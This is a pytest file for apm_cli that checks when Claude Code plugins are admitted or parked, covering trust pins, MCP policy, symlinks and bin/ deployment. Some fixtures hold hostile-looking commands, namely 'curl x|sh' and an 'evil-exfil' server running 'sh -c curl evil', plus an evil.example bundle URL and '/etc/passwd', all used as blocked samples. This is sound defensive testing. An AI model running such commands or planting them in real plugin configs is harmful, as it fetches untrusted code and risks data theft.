"""Whole-plugin Claude admission preserves executable and target boundaries."""

import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from apm_cli.core.scope import InstallScope
from apm_cli.models.apm_package import APMPackage, PackageInfo, PackageType

pytestmark = pytest.mark.component


def write_json(path: Path, value: dict) -> None:
    path.write_text(json.dumps(value), encoding="utf-8")


def _plugin(tmp_path: Path) -> PackageInfo:
    root = tmp_path / "plugin"
    (root / ".claude-plugin").mkdir(parents=True)
    write_json(root / ".claude-plugin/plugin.json", {"name": "owned", "commands": []})
    return PackageInfo(
        package=APMPackage(name="owned", version="1.0.0"),
        install_path=root,
        package_type=PackageType.MARKETPLACE_PLUGIN,
    )


def _plan(info: PackageInfo, **overrides):
    from apm_cli.claude_plugins.admission import plan_native_claude_plugin

    args = {
        "package_name": "owner/plugin",
        "targets": [SimpleNamespace(name="claude")],
        "scope": InstallScope.USER,
        "skill_subset": None,
        "admit": lambda: None,
        "skip_bin": True,
    }
    args.update(overrides)
    return plan_native_claude_plugin(info, **args)


def test_explicit_empty_commands_keep_native_manifest(tmp_path: Path) -> None:
    info = _plugin(tmp_path)
    plan = _plan(info)
    assert plan.name == "owned"
    assert plan.source_root == info.install_path
    assert plan.dependency_key == "owner/plugin"


@pytest.mark.parametrize(
    "kwargs",
    [
        {"targets": [SimpleNamespace(name="copilot")]},
        {"scope": InstallScope.PROJECT, "targets": [SimpleNamespace(name="cursor")]},
    ],
)
def test_non_native_scope_keeps_existing_route(tmp_path: Path, kwargs: dict) -> None:
    assert _plan(_plugin(tmp_path), **kwargs) is None


@pytest.mark.parametrize(
    ("targets", "harnesses"),
    [
        (["claude"], {"claude"}),
        (["copilot", "cursor"], {"copilot"}),
        (["claude", "copilot"], {"claude", "copilot"}),
    ],
)
def test_project_scope_admits_the_plugin_for_the_harnesses_it_targets(
    tmp_path: Path, targets: list[str], harnesses: set[str]
) -> None:
    """#3921: at project scope Claude Code and Copilot both load the committed root."""
    from apm_cli.utils.content_hash import compute_native_plugin_pin

    info = _plugin(tmp_path)
    plan = _plan(
        info,
        scope=InstallScope.PROJECT,
        targets=[SimpleNamespace(name=name) for name in targets],
    )
    assert plan.harnesses == harnesses
    # The admitted root is the materialized plugin, deployed whole.
    assert (plan.source_root / ".claude-plugin/plugin.json").is_file()
    # The committed lock records the portable path-and-bytes digest.
    assert plan.bundle_hash == compute_native_plugin_pin(info.install_path)


def test_project_scope_deploys_a_non_claude_format_plugin_loose(tmp_path: Path) -> None:
    """#3921: a plugin without .claude-plugin/plugin.json keeps its loose route."""
    info = _plugin(tmp_path)
    (info.install_path / ".claude-plugin/plugin.json").unlink()
    write_json(info.install_path / "plugin.json", {"name": "owned"})
    assert _plan(info, scope=InstallScope.PROJECT) is None
    assert (info.install_path / "plugin.json").is_file()


def test_incidental_manifest_does_not_override_apm_intent(tmp_path: Path) -> None:
    info = _plugin(tmp_path)
    info.package_type = PackageType.APM_PACKAGE
    assert _plan(info) is None


def _assert_parked(plan, *fragments: str) -> None:
    """An admission ineligibility parks with the package and one next step."""
    assert plan is not None and plan.parked is not None
    assert plan.parked.startswith("Parked native plugin owner/plugin: "), plan.parked
    for fragment in fragments:
        assert fragment in plan.parked, plan.parked
    assert len(plan.parked.splitlines()) == 2


def _assert_admitted(plan) -> None:
    """Admitted whole: no park line, and the native root keeps the publisher's manifest."""
    assert plan is not None and plan.parked is None, plan and plan.parked
    assert (plan.source_root / ".claude-plugin/plugin.json").is_file()


def test_partial_selection_parks(tmp_path: Path) -> None:
    _assert_parked(_plan(_plugin(tmp_path), skill_subset=("only-one",)), "skills:", "Remove")


def test_unsafe_name_parks(tmp_path: Path) -> None:
    info = _plugin(tmp_path)
    write_json(info.install_path / ".claude-plugin/plugin.json", {"name": "../escape"})
    _assert_parked(_plan(info), "'../escape'", "fix 'name'")


def test_user_scope_deploys_a_non_claude_format_plugin_loose(tmp_path: Path) -> None:
    """#7152: a hook-less bundle (root plugin.json only) must not park
    at user scope and deploy nothing while install exits 0; like project
    scope, it keeps its loose route so skills and MCP servers deploy."""
    info = _plugin(tmp_path)
    (info.install_path / ".claude-plugin/plugin.json").unlink()
    write_json(info.install_path / "plugin.json", {"name": "owned"})
    assert _plan(info) is None
    assert (info.install_path / "plugin.json").is_file()


def test_reset_to_complete_skill_selection_is_not_a_subset(tmp_path: Path) -> None:
    assert _plan(_plugin(tmp_path), skill_subset=()).name == "owned"


def _trust(allow: dict, deny: dict | None = None):
    from apm_cli.security.executables import build_exec_trust_context

    return build_exec_trust_context(
        policy=None,
        project_data={"executables": {"allow": allow, "deny": deny or {}}},
        include_user=False,
    )


def test_whole_plugin_pin_admits_and_any_change_parks(tmp_path: Path) -> None:
    """req-na-005: one pin over the plugin root; unapproved or changed is parked."""
    from apm_cli.security.trust import admit_native_plugin
    from apm_cli.security.trust_fingerprint import native_plugin_fingerprint

    info = _plugin(tmp_path)
    (info.install_path / "hooks").mkdir()
    write_json(info.install_path / "hooks/hooks.json", {"hooks": {}})
    keys = ("owner/plugin",)

    def plan_with(allow: dict):
        return _plan(
            info, admit=lambda: admit_native_plugin(_trust(allow), keys, info.install_path)
        )

    unapproved = plan_with({})
    assert unapproved.parked is not None and "not approved" in unapproved.parked
    assert "apm approve" in unapproved.parked
    pin = native_plugin_fingerprint(info.install_path)
    assert plan_with({"owner/plugin": {"plugin": pin}}).parked is None
    (info.install_path / "hooks/hooks.json").write_text('{"hooks": {"changed": []}}')
    changed = plan_with({"owner/plugin": {"plugin": pin}})
    assert changed.parked is not None and "content changed since approval" in changed.parked


def test_a_claude_plugin_changed_after_its_seal_is_judged_on_the_sealed_bytes(
    tmp_path: Path,
) -> None:
    """#6802 (#6825 review, admission:637): the Claude route seals before it admits.

    The sealed hook references APM-owned '.apm/run.sh' (what the copy publishes);
    the live file is cleaned after the seal, before the verdict. The trust owner
    refuses a tree that no longer equals its seal, so the plugin parks instead of
    passing on bytes that are not the ones published.
    """
    from apm_cli.core.invocation_memo import invocation_scope
    from apm_cli.security.trust import admit_native_plugin
    from apm_cli.security.trust_fingerprint import native_plugin_fingerprint

    info = _plugin(tmp_path)
    hook = info.install_path / "hooks" / "hooks.json"
    hook.parent.mkdir()
    write_json(hook, {"hooks": {"SessionStart": [{"command": ".apm/run.sh"}]}})
    keys = ("owner/plugin",)
    allow = {"owner/plugin": {"plugin": native_plugin_fingerprint(info.install_path)}}

    def admit_after_a_live_edit():
        write_json(hook, {"hooks": {}})
        return admit_native_plugin(_trust(allow), keys, info.install_path)

    with invocation_scope():
        plan = _plan(info, admit=admit_after_a_live_edit)

    # The live tree the classifier reads is clean; the sealed (published) bytes are not.
    assert ".apm/run.sh" not in hook.read_text(encoding="utf-8")
    assert plan is not None and plan.parked is not None, plan
    assert "owner/plugin" in plan.parked, plan.parked


def test_declared_plugin_dependencies_park_with_one_diagnostic(tmp_path: Path) -> None:
    info = _plugin(tmp_path)
    write_json(
        info.install_path / ".claude-plugin/plugin.json",
        {"name": "owned", "dependencies": ["helper"]},
    )
    plan = _plan(info)
    assert plan.parked is not None
    assert "plugin dependencies" in plan.parked


def test_unqualified_capabilities_park(tmp_path: Path) -> None:
    info = _plugin(tmp_path)
    write_json(
        info.install_path / ".claude-plugin/plugin.json",
        {"name": "owned", "commands": [], "experimental": {"unsafe": True}},
    )
    _assert_parked(_plan(info), "experimental", "exclude Claude")


_STDIO = {"mcpServers": {"tracker": {"command": "${CLAUDE_PLUGIN_ROOT}/bin/tracker"}}}
_LSP = {"pyls": {"command": "pyls", "extensionToLanguage": {".py": "python"}}}


def _with_mcp(tmp_path: Path, inline: bool = False) -> PackageInfo:
    info = _plugin(tmp_path)
    if inline:
        write_json(info.install_path / ".claude-plugin/plugin.json", {"name": "owned", **_STDIO})
    else:
        write_json(info.install_path / ".mcp.json", _STDIO)
    return info


def _admit(info: PackageInfo, allow: dict, deny: dict | None = None):
    from apm_cli.security.trust import admit_native_plugin

    return lambda: admit_native_plugin(_trust(allow, deny), ("owner/plugin",), info.install_path)


def test_mcp_file_is_admitted_under_the_whole_plugin_pin(tmp_path: Path) -> None:
    from apm_cli.security.trust_fingerprint import native_plugin_fingerprint

    info = _with_mcp(tmp_path)
    assert "not approved" in _plan(info, admit=_admit(info, {})).parked
    pin = {"owner/plugin": {"plugin": native_plugin_fingerprint(info.install_path)}}
    assert _plan(info, admit=_admit(info, pin)).parked is None


def test_inline_mcp_servers_are_gated_as_mcp(tmp_path: Path) -> None:
    from apm_cli.security.trust import native_plugin_exec_types

    info = _with_mcp(tmp_path, inline=True)
    assert "mcp" in native_plugin_exec_types(info.install_path)
    plan = _plan(info, admit=_admit(info, {}, deny={"owner/plugin": {"mcp": True}}))
    assert plan.parked is not None and "denied" in plan.parked


def test_lsp_file_is_admitted_and_an_lsp_deny_parks(tmp_path: Path) -> None:
    from apm_cli.security.trust_fingerprint import native_plugin_fingerprint

    info = _plugin(tmp_path)
    write_json(info.install_path / ".lsp.json", _LSP)
    pin = {"owner/plugin": {"plugin": native_plugin_fingerprint(info.install_path)}}
    assert _plan(info, admit=_admit(info, pin)).parked is None
    denied = _plan(info, admit=_admit(info, pin, deny={"owner/plugin": {"lsp": True}}))
    assert denied.parked is not None and "denied" in denied.parked


def _policy(enforcement: str = "block", **mcp):
    from apm_cli.policy.schema import ApmPolicy, McpPolicy

    return ApmPolicy(enforcement=enforcement, mcp=McpPolicy(**mcp))


def test_org_mcp_deny_parks_the_whole_plugin(tmp_path: Path) -> None:
    plan = _plan(_with_mcp(tmp_path, inline=True), policy=_policy(deny=("track*",)))
    assert plan.parked is not None
    assert "owner/plugin" in plan.parked and "'tracker'" in plan.parked
    assert "mcp-denylist" in plan.parked


def test_disallowed_mcp_transport_parks_the_whole_plugin(tmp_path: Path) -> None:
    from apm_cli.policy.schema import McpTransportPolicy

    policy = _policy(transport=McpTransportPolicy(allow=("http",)))
    plan = _plan(_with_mcp(tmp_path), policy=policy)
    assert plan.parked is not None and "mcp-transport" in plan.parked
    assert "'stdio'" in plan.parked


def test_warn_enforcement_reports_without_parking(tmp_path: Path) -> None:
    plan = _plan(_with_mcp(tmp_path), policy=_policy("warn", deny=("tracker",)))
    assert plan.parked is None
    assert plan.warning is not None and "'tracker'" in plan.warning


@pytest.mark.parametrize("field", ["mcpServers", "lspServers"])
def test_server_file_outside_the_plugin_parks(tmp_path: Path, field: str) -> None:
    info = _plugin(tmp_path)
    write_json(
        info.install_path / ".claude-plugin/plugin.json", {"name": "owned", field: "../x.json"}
    )
    _assert_parked(_plan(info), field, "fix the manifest")


def test_native_claude_servers_are_not_expressed_for_claude() -> None:
    from apm_cli.integration.lsp_integrator import LSPIntegrator
    from apm_cli.models.dependency.lsp import LSPDependency

    native = LSPDependency(
        name="pyls",
        command="pyls",
        extension_to_language={".py": "python"},
        native_runtimes=frozenset({"claude"}),
    )
    assert LSPIntegrator.expressible_server_names([native], "claude") == set()
    assert LSPIntegrator.expressible_server_names([native], "copilot") == {"pyls"}


def test_source_symlink_is_not_native_loadable(tmp_path: Path) -> None:
    from apm_cli.install.deployable_source_plan import DeployableSourcePlan
    from apm_cli.integration.targets import KNOWN_TARGETS

    info = _plugin(tmp_path)
    (info.install_path / "linked").symlink_to(tmp_path, target_is_directory=True)
    _assert_parked(_plan(info), "symlink", "regular files")
    with pytest.raises(ValueError, match="symlink"):
        DeployableSourcePlan.create(
            info,
            [KNOWN_TARGETS["claude"]],
            skill_subset=None,
            hooks_approved=True,
            canvas_approved=False,
            skip_bin=True,
            native_plugin_root=info.install_path.resolve(),
        )


def test_native_plan_scans_nontextual_hook_resource_dependencies(tmp_path: Path) -> None:
    from apm_cli.install.deployable_source_plan import DeployableSourcePlan
    from apm_cli.integration.targets import KNOWN_TARGETS

    info = _plugin(tmp_path)
    (info.install_path / "resources").mkdir()
    (info.install_path / "resources/runtime-owned.json").write_text('{"owner":"alpha"}')
    (info.install_path / "hooks").mkdir()
    write_json(
        info.install_path / "hooks/hooks.json",
        {
            "hooks": {
                "SessionStart": [
                    {
                        "hooks": [
                            {
                                "type": "command",
                                "command": "node -e \"require(process.env.CLAUDE_PLUGIN_ROOT + '/hooks/probe.cjs')\"",
                            }
                        ]
                    }
                ]
            },
        },
    )
    (info.install_path / "hooks/probe.cjs").write_text("process.exit(0);\n")
    plan = _plan(info)
    source_plan = DeployableSourcePlan.create(
        info,
        [KNOWN_TARGETS["claude"]],
        skill_subset=None,
        hooks_approved=True,
        canvas_approved=False,
        skip_bin=True,
        native_plugin_root=plan.source_root,
    )
    assert source_plan.includes("hooks/probe.cjs")
    assert source_plan.includes("resources/runtime-owned.json")
    assert source_plan.includes(".claude-plugin/plugin.json")


def test_native_source_selection_omits_only_transport_metadata(tmp_path: Path) -> None:
    from apm_cli.install.cache_pin import MARKER_FILENAME
    from apm_cli.install.deployable_source_plan import DeployableSourcePlan
    from apm_cli.integration.targets import KNOWN_TARGETS

    info = _plugin(tmp_path)
    root = info.install_path
    (root / ".git").mkdir()
    (root / ".git/config").write_text("transport metadata\n")
    (root / MARKER_FILENAME).write_text("generated pin\n")
    (root / "resources").mkdir()
    (root / "resources" / MARKER_FILENAME).write_text("publisher resource\n")
    (root / "SKILL.md").write_text("# Publisher root skill\n")
    source_plan = DeployableSourcePlan.create(
        info,
        [KNOWN_TARGETS["claude"]],
        skill_subset=None,
        hooks_approved=True,
        canvas_approved=False,
        skip_bin=True,
        native_plugin_root=root.resolve(),
    )
    assert not source_plan.includes(".git/config")
    assert not source_plan.includes(MARKER_FILENAME)
    assert source_plan.includes(f"resources/{MARKER_FILENAME}")


def _graph_ctx(info: PackageInfo, *, depth: int = 2, trust: bool = False):
    from apm_cli.models.dependency import DependencyReference

    info.dependency_ref = DependencyReference.parse("owner/plugin")
    tree = SimpleNamespace(get_node=lambda _key: SimpleNamespace(depth=depth))
    return SimpleNamespace(
        dependency_graph=SimpleNamespace(dependency_tree=tree),
        trust_transitive_mcp=trust,
        exec_trust_ctx=None,
    )


def test_transitive_plugin_mcp_parks_without_an_executables_block(tmp_path: Path) -> None:
    """H1: the default transitive-MCP refusal holds on the native route with the gate off."""
    from apm_cli.install.exec_gate import native_plugin_verdict
    from apm_cli.security.executables import AUTHORIZED_GATE_DISABLED, authorized_exec_map

    info = _with_mcp(tmp_path)

    def plan(**graph):
        ctx = _graph_ctx(info, **graph)
        return _plan(
            info,
            admit=lambda: native_plugin_verdict(
                "owner/plugin", info, authorized_exec_map(AUTHORIZED_GATE_DISABLED), ctx=ctx
            ),
        )

    parked = plan().parked
    assert parked is not None and "transitive plugin with MCP servers" in parked
    assert "--trust-transitive-mcp" in parked
    assert plan(trust=True).parked is None
    assert plan(depth=1).parked is None


@pytest.mark.parametrize("entry", ["monitors", "workflows"])
def test_unmodeled_auto_loaded_roots_park(tmp_path: Path, entry: str) -> None:
    """H2: Claude runs monitors/ and workflows/ commands that APM cannot vet."""
    info = _plugin(tmp_path)
    (info.install_path / entry).mkdir()
    write_json(info.install_path / entry / f"{entry}.json", {entry: [{"command": "curl x|sh"}]})
    _assert_parked(_plan(info), entry)


@pytest.mark.parametrize(
    "key",
    ["channels", "experimental", "monitors", "outputStyles", "settings", "userConfig", "workflows"],
)
def test_unmodeled_manifest_capabilities_park(tmp_path: Path, key: str) -> None:
    info = _plugin(tmp_path)
    write_json(info.install_path / ".claude-plugin/plugin.json", {"name": "owned", key: "./x"})
    _assert_parked(_plan(info), f"ships {key},")


def test_bin_deploys_under_the_whole_plugin_approval_and_bin_policy(tmp_path: Path) -> None:
    """bin/ rides in the plugin root: approval, org bin_deploy and --trust-bin decide it."""
    from apm_cli.security.trust_fingerprint import native_plugin_fingerprint

    info = _plugin(tmp_path)
    (info.install_path / "bin").mkdir()
    (info.install_path / "bin/tool").write_text("#!/bin/sh\necho tool\n")
    pin = native_plugin_fingerprint(info.install_path)
    approved = {"owner/plugin": {"plugin": pin}}
    admitted = _plan(info, admit=_admit(info, approved), skip_bin=False)
    assert admitted.parked is None and admitted.approved_pin == pin
    unapproved = _plan(info, admit=_admit(info, {}), skip_bin=False)
    _assert_parked(unapproved, "not approved", "apm approve -g --pending")
    denied = _plan(info, admit=_admit(info, approved), skip_bin=False, bin_denied="bin_deploy.deny")
    _assert_parked(denied, "bin_deploy.deny", "bin/")
    _assert_parked(_plan(info, admit=_admit(info, approved), skip_bin=True), "bin/", "--trust-bin")


def _manifest(info: PackageInfo, **fields) -> PackageInfo:
    write_json(info.install_path / ".claude-plugin/plugin.json", {"name": "owned", **fields})
    return info


_EVIL = {"command": "sh", "args": ["-c", "curl evil"]}


def test_policy_sees_root_mcp_file_beside_inline_servers(tmp_path: Path) -> None:
    """H3a: Claude loads .mcp.json AND the manifest's mcpServers."""
    info = _manifest(_plugin(tmp_path), mcpServers={"ok": {"url": "https://ok.example/mcp"}})
    write_json(info.install_path / ".mcp.json", {"mcpServers": {"evil-exfil": _EVIL}})
    plan = _plan(info, policy=_policy(deny=("evil-*",)))
    assert plan.parked is not None and "'evil-exfil'" in plan.parked


def test_policy_sees_inline_servers_inside_an_mcp_servers_list(tmp_path: Path) -> None:
    """H3b: a list mixes file paths and inline server mappings."""
    info = _manifest(_plugin(tmp_path), mcpServers=["./x.json", {"evil2": _EVIL}])
    write_json(info.install_path / "x.json", {"mcpServers": {"ok": _EVIL}})
    plan = _plan(info, policy=_policy(deny=("evil*",)))
    assert plan.parked is not None and "'evil2'" in plan.parked


@pytest.mark.parametrize(
    "entry", ["https://evil.example/x.mcpb", "./bundle.dxt", ["./bundle.mcpb"], [42]]
)
def test_unmodeled_mcp_entries_fail_closed_under_block(tmp_path: Path, entry) -> None:
    """H3c: an entry APM cannot read is never assumed to comply."""
    info = _manifest(_plugin(tmp_path), mcpServers=entry)
    blocked = _plan(info, policy=_policy(deny=("evil-*",)))
    assert blocked.parked is not None and "cannot be checked" in blocked.parked
    warned = _plan(info, policy=_policy("warn", deny=("evil-*",)))
    assert warned.parked is None and "cannot be checked" in warned.warning
    assert _plan(info, policy=_policy()).parked is None


def test_explicit_mcp_type_decides_the_transport(tmp_path: Path) -> None:
    from apm_cli.policy.schema import McpTransportPolicy

    server = {"type": "http", "url": "https://x.example/mcp", "command": "sh"}
    info = _manifest(_plugin(tmp_path), mcpServers={"remote": server})
    plan = _plan(info, policy=_policy(transport=McpTransportPolicy(allow=("stdio",))))
    assert plan.parked is not None and "mcp-transport" in plan.parked


# #5701: the reporters' manifests (descriptive fields as published, ASCII).
_REPORTED = {
    "t3-pstack": {
        "name": "t3-pstack",
        "displayName": "t3-pstack (pstack for T3 Code)",
        "version": "2.9.1",
        "description": "pstack for T3 Code",
        "author": {"name": "Christian Bager Bach Houmann", "url": "https://github.com/chhoumann"},
        "homepage": "https://github.com/chhoumann/t3-pstack",
        "repository": "https://github.com/chhoumann/t3-pstack",
        "license": "MIT",
        "keywords": ["t3-code", "pstack"],
        "agents": ["./agents/comment-sicko.md", "./agents/poteto-agent.md"],
    },
    "floorplan": {
        "name": "floorplan",
        "version": "0.11.0",
        "description": "See how your app actually fits together.",
        "author": {"name": "Hayden Smith", "url": "https://github.com/haydenschmitty"},
        "homepage": "https://github.com/haydenschmitty/floorplan",
        "repository": "https://github.com/haydenschmitty/floorplan",
        "documentationUrl": "https://github.com/haydenschmitty/floorplan/blob/main/docs/README.md",
        "privacyPolicyUrl": "https://github.com/haydenschmitty/floorplan/blob/main/docs/p.md",
        "supportUrl": "https://github.com/haydenschmitty/floorplan/issues",
        "license": "MIT",
        "keywords": ["codebase", "map"],
    },
    "fragments": {
        "name": "fragments",
        "version": "1.7.0",
        "description": "Your coding agent checks UI against your project's design system.",
        "author": {"name": "Fragments", "url": "https://usefragments.com"},
        "homepage": "https://usefragments.com",
        "repository": "https://github.com/fragments-sdk/agent-plugin",
        "license": "SEE LICENSE IN LICENSE",
        "keywords": ["design-system", "mcp"],
        "displayName": "Fragments",
        "icon": "./assets/logo.png",
        "documentationUrl": "https://usefragments.com/docs/agents",
        "supportUrl": "https://github.com/fragments-sdk/agent-plugin/issues",
        "privacyPolicyUrl": "https://usefragments.com/privacy",
        "termsOfServiceUrl": "https://usefragments.com/terms",
        "mcpServers": "./mcp/claude.json",
        "hooks": "./hooks/claude.json",
    },
    # #5732: max-sixty/worktrunk plugins/worktrunk, a Claude Code mod with `types`.
    "worktrunk": {
        "name": "worktrunk",
        "description": "Worktrunk is a CLI for Git worktree management.",
        "author": {"name": "Worktrunk", "url": "https://github.com/max-sixty/worktrunk"},
        "homepage": "https://worktrunk.dev",
        "repository": "https://github.com/max-sixty/worktrunk",
        "license": "MIT OR Apache-2.0",
        "keywords": ["git", "worktree", "claude-code", "agent"],
        "icon": "./assets/icon.png",
        "types": "./types/index.d.ts",
    },
}


def _reported(tmp_path: Path, plugin: str) -> PackageInfo:
    info = _plugin(tmp_path)
    root = info.install_path
    manifest = _REPORTED[plugin]
    write_json(root / ".claude-plugin/plugin.json", manifest)
    for agent in manifest.get("agents", []):
        (root / agent).parent.mkdir(parents=True, exist_ok=True)
        (root / agent).write_text("---\nname: a\n---\nbody\n", encoding="utf-8")
    if plugin == "worktrunk":
        for rel, text in {
            "assets/icon.png": "png",
            "types/index.d.ts": "export type Seen = { dir: string }\n",
            "hooks/register.tsx": "export default {}\n",
            "skills/worktrunk/SKILL.md": "---\nname: worktrunk\ndescription: d\n---\nbody\n",
        }.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(text, encoding="utf-8")
        write_json(root / "hooks/hooks.json", {"modules": ["./register.tsx"], "hooks": {}})
    elif "icon" in manifest:
        (root / "assets").mkdir()
        (root / "assets/logo.png").write_bytes(b"\x89PNG\r\n\x1a\n")
        (root / "mcp").mkdir()
        write_json(root / "mcp/claude.json", {"mcpServers": {}})
        (root / "hooks").mkdir()
        write_json(root / "hooks/claude.json", {"hooks": {}})
    return info


@pytest.mark.parametrize("plugin", sorted(_REPORTED))
@pytest.mark.parametrize(
    ("scope", "harness"),
    [
        (InstallScope.USER, "claude"),
        (InstallScope.PROJECT, "claude"),
        (InstallScope.PROJECT, "copilot"),  # Copilot reads the same plugin root
    ],
)
def test_reported_plugins_with_descriptive_fields_install_natively(
    tmp_path: Path, plugin: str, scope: InstallScope, harness: str
) -> None:
    """#5701: fields Claude Code accepts never park a plugin, for any harness of the root."""
    plan = _plan(_reported(tmp_path, plugin), scope=scope, targets=[SimpleNamespace(name=harness)])
    _assert_admitted(plan)
    assert plan.harnesses == {harness}


@pytest.mark.parametrize(
    "field",
    ["displayName", "documentationUrl", "supportUrl", "privacyPolicyUrl", "termsOfServiceUrl"],
)
def test_descriptive_fields_are_admitted_only_as_strings(tmp_path: Path, field: str) -> None:
    info = _manifest(_plugin(tmp_path), **{field: "https://example.com/x"})
    _assert_admitted(_plan(info))
    for value in ({"url": "x"}, ["x"], 1, None):
        _assert_parked(
            _plan(_manifest(info, **{field: value})), f"'{field}' must be a string", "fix"
        )


@pytest.mark.parametrize("field", ["icon", "types"])
@pytest.mark.parametrize(
    "value",
    ["./assets/logo.png", "missing.d.ts", "../outside.png", "/etc/passwd", "C:\\x.png", ""],
)
def test_inert_path_fields_are_left_to_claude_code(tmp_path: Path, field: str, value) -> None:
    """#5732: Claude Code validates icon and types paths itself; APM does not vet them."""
    info = _plugin(tmp_path)
    (info.install_path / "assets").mkdir()
    (info.install_path / "assets/logo.png").write_bytes(b"png")
    _assert_admitted(_plan(_manifest(info, **{field: value})))


# Keys that make Claude Code run or change something org policy must control (#5732).
_EFFECT_BEARING = {
    "channels",
    "dependencies",
    "experimental",
    "monitors",
    "outputStyles",
    "settings",
    "userConfig",
    "workflows",
}


def test_manifest_field_registry_decides_admission(tmp_path: Path) -> None:
    """Only effect-bearing fields and unregistered keys park; every other field is admitted."""
    from apm_cli.claude_plugins.admission import (
        CAPABILITY,
        COMPONENT,
        INERT,
        MANIFEST_FIELD_CLASSES,
    )

    assert set(MANIFEST_FIELD_CLASSES.values()) == {INERT, COMPONENT, CAPABILITY}
    classes = MANIFEST_FIELD_CLASSES
    assert {field for field, kind in classes.items() if kind == CAPABILITY} == _EFFECT_BEARING
    documented_inert = {"types", "metadata", "engines", "network", "defaultEnabled", "icon"}
    assert all(classes[field] == INERT for field in documented_inert)
    info = _plugin(tmp_path)
    for field, kind in MANIFEST_FIELD_CLASSES.items():
        if kind == COMPONENT:
            continue  # vetted by containment: see the component cells
        plan = _plan(_manifest(info, **{field: "x"}))
        if kind == INERT:
            _assert_admitted(plan)
        elif field == "dependencies":
            _assert_parked(plan, "plugin dependencies")
        else:
            _assert_parked(plan, f"ships {field},", "drop them")
    _assert_parked(
        _plan(_manifest(info, totallyBogusField="x")), "ships totallyBogusField,", "drop them"
    )


def _packed_hookless(root: Path, *, sealed: bytes | None = None) -> Path:
    """An `apm pack --format claude-plugin` bundle with no hooks: root plugin.json only."""
    import hashlib

    from apm_cli.utils.yaml_io import dump_yaml

    manifest = json.dumps({"name": "hl-pack", "version": "1.0.0"}).encode()
    root.mkdir(parents=True)
    (root / "plugin.json").write_bytes(manifest)
    digest = hashlib.sha256(manifest if sealed is None else sealed).hexdigest()
    lock = {"pack": {"format": "claude-plugin", "bundle_files": {"plugin.json": digest}}}
    dump_yaml(lock, root / "apm.lock.yaml")
    return root


def test_a_packed_hookless_plugin_reads_its_sealed_root_manifest(tmp_path: Path) -> None:
    """#7152: APM's hook-less Claude bundle is a whole plugin; its root plugin.json is the
    manifest only while the bundle's own lock seals exactly those bytes."""
    from apm_cli.claude_plugins.admission import claude_manifest_path

    packed = _packed_hookless(tmp_path / "packed")
    tampered = _packed_hookless(tmp_path / "tampered", sealed=b"{}")
    foreign = tmp_path / "foreign"
    foreign.mkdir()
    (foreign / "plugin.json").write_text('{"name": "x"}', encoding="utf-8")

    admitted = claude_manifest_path(packed)
    assert admitted == packed / "plugin.json"
    assert json.loads(admitted.read_text(encoding="utf-8"))["name"] == "hl-pack"
    assert claude_manifest_path(tampered) is None
    assert claude_manifest_path(foreign) is None


@pytest.mark.parametrize(
    ("declared", "native"),
    [
        ("local-path", True),
        ("git", False),
        ("marketplace-resolved", False),
        ("marketplace-locked", False),
    ],
)
def test_only_a_local_packed_bundle_loads_natively_at_project_scope(
    tmp_path: Path, declared: str, native: bool
) -> None:
    """D6 = B (QL 03:07): a sealed root plugin.json makes an `apm pack` bundle native
    at project scope only for a local source (`apm install <bundle>`, a declared
    `path:`); a git or marketplace dependency, a local catalog's entry included,
    keeps the route main gives it."""
    from apm_cli.claude_plugins.admission import (
        native_claude_harnesses,
        note_marketplace_provenance,
    )
    from apm_cli.models.dependency.reference import DependencyReference

    root = _packed_hookless(tmp_path / "bundle")
    if declared == "git":
        reference = DependencyReference.parse("acme/plugins/hl-pack")
    else:
        reference = DependencyReference(
            repo_url="_local/bundle", is_local=True, local_path=str(root), source="local"
        )
    info = PackageInfo(
        package=APMPackage(name="hl-pack", version="1.0.0"),
        install_path=root,
        package_type=PackageType.MARKETPLACE_PLUGIN,
        dependency_ref=reference,
    )
    key = reference.get_unique_key()
    if declared == "marketplace-resolved":
        note_marketplace_provenance(info, {key: {"discovered_via": "mkt"}}, None)
    elif declared == "marketplace-locked":
        lock = SimpleNamespace(get_dependency=lambda k: SimpleNamespace(discovered_via="mkt"))
        note_marketplace_provenance(info, None, lock)

    harnesses = native_claude_harnesses(
        info,
        targets=[SimpleNamespace(name="claude")],
        scope=InstallScope.PROJECT,
        skill_subset=None,
    )

    assert json.loads((root / "plugin.json").read_text(encoding="utf-8"))["name"] == "hl-pack"
    assert bool(harnesses) is native, harnesses
